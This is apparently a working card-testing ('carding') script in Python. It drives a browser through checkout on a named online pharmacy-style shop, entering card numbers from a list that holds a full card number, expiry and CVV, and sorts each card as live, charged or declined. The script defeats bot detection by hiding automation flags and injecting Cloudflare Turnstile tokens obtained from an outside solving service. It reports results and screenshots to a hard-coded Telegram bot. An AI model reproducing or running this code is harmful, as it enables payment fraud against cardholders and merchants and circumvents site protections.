import asyncio
import base64
import json
import random
import sys
import traceback
import uuid
from urllib.parse import urlparse

import requests


# ═══════════════════════════════════════════════════════════════════
# CONFIG
# ═══════════════════════════════════════════════════════════════════
TELEGRAM_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TELEGRAM_CHAT_ID = 6843321125

SITE = "https://medicalmonks.com"
PRODUCT_URL_OR_ID = "https://medicalmonks.com/product/baza-protect/"

UMBRA_URL = "https://sources-blvd-reduced-renewal.trycloudflare.com"
UMBRA_KEY = "akana123"

USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/137.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/17.0 Safari/605.1.15",
)

FIRST_NAMES = ("Wafa", "James", "Mike", "Sarah", "Karen", "David", "Lisa", "Mark", "Emma", "Chris")
LAST_NAMES = ("Bro", "Nguyen", "Patel", "Carter", "Miller", "Davis", "Wilson", "Anderson", "Taylor", "Thomas")

CARDS = [
    {"number": "4269380085791246", "month": "05", "year": "2028", "cvv": "864"},
]


def log(*args):
    msg = " ".join(str(a) for a in args)
    print(msg, flush=True)
    sys.stdout.flush()
    try:
        send_telegram(msg)
    except Exception:
        pass


def send_telegram(text, parse_mode=None):
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        payload = {"chat_id": TELEGRAM_CHAT_ID, "text": text[:4000]}
        if parse_mode:
            payload["parse_mode"] = parse_mode
        requests.post(url, data=payload, timeout=15)
    except Exception as e:
        print(f"[TG] send failed: {e}", flush=True)


def send_telegram_photo(photo_bytes, caption=""):
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendPhoto"
        files = {"photo": ("screenshot.png", photo_bytes, "image/png")}
        data = {"chat_id": TELEGRAM_CHAT_ID, "caption": caption[:1000]}
        requests.post(url, data=data, files=files, timeout=30)
    except Exception as e:
        print(f"[TG] photo send failed: {e}", flush=True)


def build_billing():
    return {
        "first_name": random.choice(FIRST_NAMES),
        "last_name": random.choice(LAST_NAMES),
        "address_1": "W232N2950 Roundy Cir E",
        "city": "Pewaukee",
        "state": "WI",
        "postcode": "53072",
        "country": "US",
        "phone": "(449) 853 6712",
        "email": f"test{random.randint(100,9999)}@gmail.com",
    }


def classify_response(page_text):
    """تصنيف رد الموقع بناءً على النص المكتوب فيه بالظبط"""
    txt = page_text.lower()

    if "insufficient" in txt or "insufficient_funds" in txt:
        return "LIVE"

    # التصنيف الدقيق للـ CHARGE بناءً على النص اللي إنت بعته
    charge_phrases = [
        "rejoice! your journey is complete",
        "better health is on its way",
        "thank you for entrusting your care to us",
        "your medical monks order is confirmed"
    ]
    
    for phrase in charge_phrases:
        if phrase in txt:
            return "CHARGE"

    return "DECLINED"


# ═══════════════════════════════════════════════════════════════════
# UMBRA SOLVER
# ═══════════════════════════════════════════════════════════════════
class UmbraSolver:
    def __init__(self, debug=True):
        self.api_url = UMBRA_URL.rstrip("/")
        self.api_key = UMBRA_KEY
        self.debug = debug

    def solve(self, site_url, timeout=180):
        try:
            full_url = f"{self.api_url}/v1/cloudflare/turnstile"
            if self.debug:
                log(f"[UMBRA] calling {full_url}")
            r = requests.get(
                full_url,
                params={"url": site_url},
                headers={"X-API-Key": self.api_key},
                timeout=timeout,
                verify=False,
            )
            if r.status_code != 200:
                log(f"[UMBRA] HTTP {r.status_code}: {r.text[:200]}")
                return "", {}
            data = r.json()
            if not data.get("ok"):
                log(f"[UMBRA] failed: {data.get('error', 'unknown')}")
                return "", {}
            result = data.get("result", {})
            if not result.get("success"):
                log(f"[UMBRA] result failed: {result.get('error', 'unknown')}")
                return "", {}
            token = result.get("token", "")
            cookies = result.get("cookies", {}) or {}
            log(f"[UMBRA] ✅ token: {token[:50]}...")
            return token, cookies
        except Exception as e:
            log(f"[UMBRA] exception: {e}")
            return "", {}


# ═══════════════════════════════════════════════════════════════════
# PLAYWRIGHT CHECKOUT
# ═══════════════════════════════════════════════════════════════════
class PlaywrightCheckout:
    def __init__(self, site_url):
        self.base_url = site_url.rstrip("/")
        self.checkout_url = f"{self.base_url}/checkout/"
        self.umbra = UmbraSolver(debug=True)

    async def _smart_fill(self, page, selectors, value):
        for sel in selectors:
            try:
                loc = page.locator(sel).first
                if await loc.count() > 0:
                    await loc.fill(value)
                    return True
            except Exception:
                continue
        return False

    async def _smart_click(self, page, selectors):
        for sel in selectors:
            try:
                loc = page.locator(sel).first
                if await loc.count() > 0 and await loc.is_visible():
                    await loc.click()
                    return True
            except Exception:
                continue
        return False

    async def _screenshot(self, page, caption):
        try:
            png = await page.screenshot(full_page=True)
            send_telegram_photo(png, caption)
        except Exception as e:
            log(f"[SCREENSHOT] failed: {e}")

    async def _clear_card_fields(self, page):
        try:
            for name in ("braintree-hosted-field-number",
                         "braintree-hosted-field-expirationDate",
                         "braintree-hosted-field-cvv"):
                frame = page.frame_locator(f'iframe[name="{name}"]')
                await frame.locator('input').first.fill("")
            return True
        except Exception as e:
            log(f"[CLEAR] error: {e}")
            return False

    async def _fill_card(self, page, card_num, expiry, cvv):
        try:
            number_frame = page.frame_locator('iframe[name="braintree-hosted-field-number"]')
            await number_frame.locator('input').first.fill(card_num)
            exp_frame = page.frame_locator('iframe[name="braintree-hosted-field-expirationDate"]')
            await exp_frame.locator('input').first.fill(expiry)
            cvv_frame = page.frame_locator('iframe[name="braintree-hosted-field-cvv"]')
            await cvv_frame.locator('input').first.fill(cvv)
            return True
        except Exception as e:
            log(f"[FILL] error: {e}")
            return False

    async def run(self, cards, product_url_or_id):
        try:
            from patchright.async_api import async_playwright
        except ImportError:
            log("[FATAL] patchright not installed")
            return {"status": "ERROR", "message": "patchright missing"}

        log("=" * 60)
        log(f"🚀 STARTING — {len(cards)} cards, product: {product_url_or_id}")
        log("=" * 60)

        async with async_playwright() as p:
            log("[RUN] launching browser...")
            browser = await p.chromium.launch(
                headless=False,
                args=[
                    "--disable-blink-features=AutomationControlled",
                    "--no-sandbox",
                    "--disable-dev-shm-usage",
                ],
            )
            context = await browser.new_context(
                user_agent=random.choice(USER_AGENTS),
                viewport={"width": 1366, "height": 900},
                locale="en-US",
            )
            await context.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                window.chrome = {runtime: {}};
            """)
            page = await context.new_page()

            page.on("console", lambda msg: log(f"[BROWSER] {msg.type}: {msg.text[:200]}"))
            page.on("pageerror", lambda err: log(f"[PAGE ERROR] {err}"))
            page.on("requestfailed", lambda req: log(f"[REQ FAILED] {req.method} {req.url} -> {req.failure}"))

            try:
                # 1. إضافة المنتج للسلة
                if isinstance(product_url_or_id, int) or str(product_url_or_id).isdigit():
                    log(f"[1] adding product {product_url_or_id} to cart...")
                    await page.goto(
                        f"{self.base_url}/?add-to-cart={product_url_or_id}",
                        wait_until="domcontentloaded", timeout=60000,
                    )
                else:
                    log(f"[1] opening product URL: {product_url_or_id}")
                    await page.goto(product_url_or_id, wait_until="domcontentloaded", timeout=60000)
                    await page.wait_for_timeout(2000)
                    await self._smart_click(page, [
                        'button[name="add-to-cart"]',
                        'button.single_add_to_cart_button',
                        'button:has-text("Add to Cart")',
                    ])
                await page.wait_for_timeout(3000)
                log(f"[1] ✅ cart: {page.url}")

                # 2. الذهاب للـ checkout
                log(f"[2] going to checkout...")
                await page.goto(self.checkout_url, wait_until="domcontentloaded", timeout=60000)
                await page.wait_for_timeout(3000)
                log(f"[2] ✅ landed: {page.url}")

                # 3. ملء الشيبينج
                billing = build_billing()
                log(f"[3] filling shipping: {billing['first_name']} {billing['last_name']}, {billing['city']} {billing['state']}")
                await self._smart_fill(page, ['#shipping_first_name', '[name="shipping_first_name"]'], billing["first_name"])
                await self._smart_fill(page, ['#shipping_last_name', '[name="shipping_last_name"]'], billing["last_name"])
                await self._smart_fill(page, ['#shipping_address_1', '[name="shipping_address_1"]'], billing["address_1"])
                await self._smart_fill(page, ['#shipping_city', '[name="shipping_city"]'], billing["city"])
                await self._smart_fill(page, ['#shipping_postcode', '[name="shipping_postcode"]'], billing["postcode"])
                await self._smart_fill(page, ['#shipping_phone', '[name="shipping_phone"]'], billing["phone"])
                await self._smart_fill(page, ['#billing_email', '[name="billing_email"]'], billing["email"])
                try:
                    await page.select_option('#shipping_country, [name="shipping_country"]', 'US')
                    await page.select_option('#shipping_state, [name="shipping_state"]', 'WI')
                except Exception:
                    pass
                log("[3] ✅ shipping filled")

                # 4. Continue to shipping
                log("[4] continue to shipping...")
                await self._smart_click(page, [
                    '#continue-to-shipping-btn',
                    'button:has-text("Continue to Shipping")',
                    'button[name="continue"]',
                ])
                await page.wait_for_timeout(3000)

                # 5. shipping method
                try:
                    radio = page.locator('input[name="shipping_method[0]"]').first
                    if await radio.count() > 0:
                        await radio.check()
                except Exception:
                    pass
                log("[5] ✅ shipping method selected")

                # 6. Continue to payment
                log("[6] continue to payment...")
                await self._smart_click(page, [
                    '#continue-to-payment-btn',
                    'button:has-text("Continue to Payment")',
                ])
                await page.wait_for_timeout(3000)

                # 7. braintree_cc
                log("[7] selecting braintree_cc...")
                try:
                    await page.check('#payment_method_braintree_cc')
                except Exception:
                    pass
                await page.wait_for_timeout(2000)

                # 8. Turnstile
                log("[8] solving turnstile...")
                turnstile_token, cookies = self.umbra.solve(self.checkout_url)
                if turnstile_token:
                    injected = await page.evaluate(
                        """(token) => {
                            const el = document.querySelector('input[name="cf-turnstile-response"]');
                            if (el) { el.value = token; el.dispatchEvent(new Event('input', {bubbles: true})); }
                            return !!el;
                        }""",
                        turnstile_token,
                    )
                    log(f"[8] ✅ turnstile: {injected}")
                else:
                    log("[8] ⚠️ no turnstile token — will try anyway")

                # 9. لوب البطاقات
                results = []
                for idx, card in enumerate(cards):
                    log("=" * 60)
                    log(f"💳 CARD {idx+1}/{len(cards)}: {card['number'][:6]}...{card['number'][-4:]}")
                    log("=" * 60)

                    if idx > 0:
                        log(f"[CARD {idx+1}] clearing previous fields...")
                        await self._clear_card_fields(page)
                        await page.wait_for_timeout(1000)

                    exp_year = card["year"] if len(card["year"]) == 4 else "20" + card["year"]
                    expiry = f"{card['month']}/{exp_year[2:]}"
                    log(f"[CARD {idx+1}] filling {card['number'][:6]}...{card['number'][-4:]} exp={expiry}")
                    filled = await self._fill_card(page, card["number"], expiry, card["cvv"])
                    if not filled:
                        log(f"[CARD {idx+1}] ❌ fill failed, skipping")
                        results.append({"card": card['number'][-4:], "status": "FILL_FAILED"})
                        continue
                    log(f"[CARD {idx+1}] ✅ filled")
                    await page.wait_for_timeout(2000)

                    # Place Order
                    log(f"[CARD {idx+1}] clicking Place Order...")
                    clicked = await self._smart_click(page, [
                        '#place_order',
                        'button:has-text("Place Order")',
                        'button[type="submit"].alt',
                    ])
                    log(f"[CARD {idx+1}] place_order clicked: {clicked}")

                    log(f"[CARD {idx+1}] waiting 15s for response...")
                    await page.wait_for_timeout(15000)

                    page_text = await page.inner_text('body')
                    page_url = page.url
                    
                    status = classify_response(page_text)

                    if status == "CHARGE":
                        log(f"[CARD {idx+1}] ✅✅✅ CHARGE")
                        log(f"[CARD {idx+1}] URL: {page_url}")
                        await self._screenshot(page, f"✅ CHARGE — card ...{card['number'][-4:]}")
                        results.append({"card": card['number'][-4:], "status": "CHARGE", "url": page_url})
                        return {"status": "CHARGE", "card": card['number'], "results": results, "url": page_url}

                    if status == "LIVE":
                        log(f"[CARD {idx+1}] 💵 LIVE")
                        results.append({"card": card['number'][-4:], "status": "LIVE"})
                    else:
                        log(f"[CARD {idx+1}] ❌ DECLINED")
                        results.append({"card": card['number'][-4:], "status": "DECLINED"})

                    # لو الصفحة اتغيرت، ارجع للـ checkout
                    if '/checkout/' not in page_url and 'order-received' not in page_url:
                        log(f"[CARD {idx+1}] page changed, going back to checkout...")
                        await page.goto(self.checkout_url, wait_until="domcontentloaded", timeout=60000)
                        await page.wait_for_timeout(3000)

                log("=" * 60)
                log("❌ ALL CARDS FAILED")
                log("=" * 60)
                await self._screenshot(page, "❌ ALL CARDS FAILED")
                return {"status": "ALL_FAILED", "results": results}

            except Exception as e:
                log(f"[FATAL] {e}")
                traceback.print_exc()
                await self._screenshot(page, f"❌ ERROR: {str(e)[:200]}")
                return {"status": "ERROR", "message": str(e)[:300]}
            finally:
                log("[RUN] closing browser...")
                await browser.close()


async def main():
    log("=" * 60)
    log(f"🚀 Testing {SITE}")
    log(f"Product: {PRODUCT_URL_OR_ID}")
    log(f"Cards: {len(CARDS)}")
    log("=" * 60)

    checkout = PlaywrightCheckout(SITE)
    result = await checkout.run(CARDS, PRODUCT_URL_OR_ID)

    log("=" * 60)
    log("📊 FINAL RESULT:")
    log(json.dumps(result, indent=2, ensure_ascii=False))
    log("=" * 60)


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except Exception as e:
        log(f"💥 FATAL: {e}")
        traceback.print_exc()
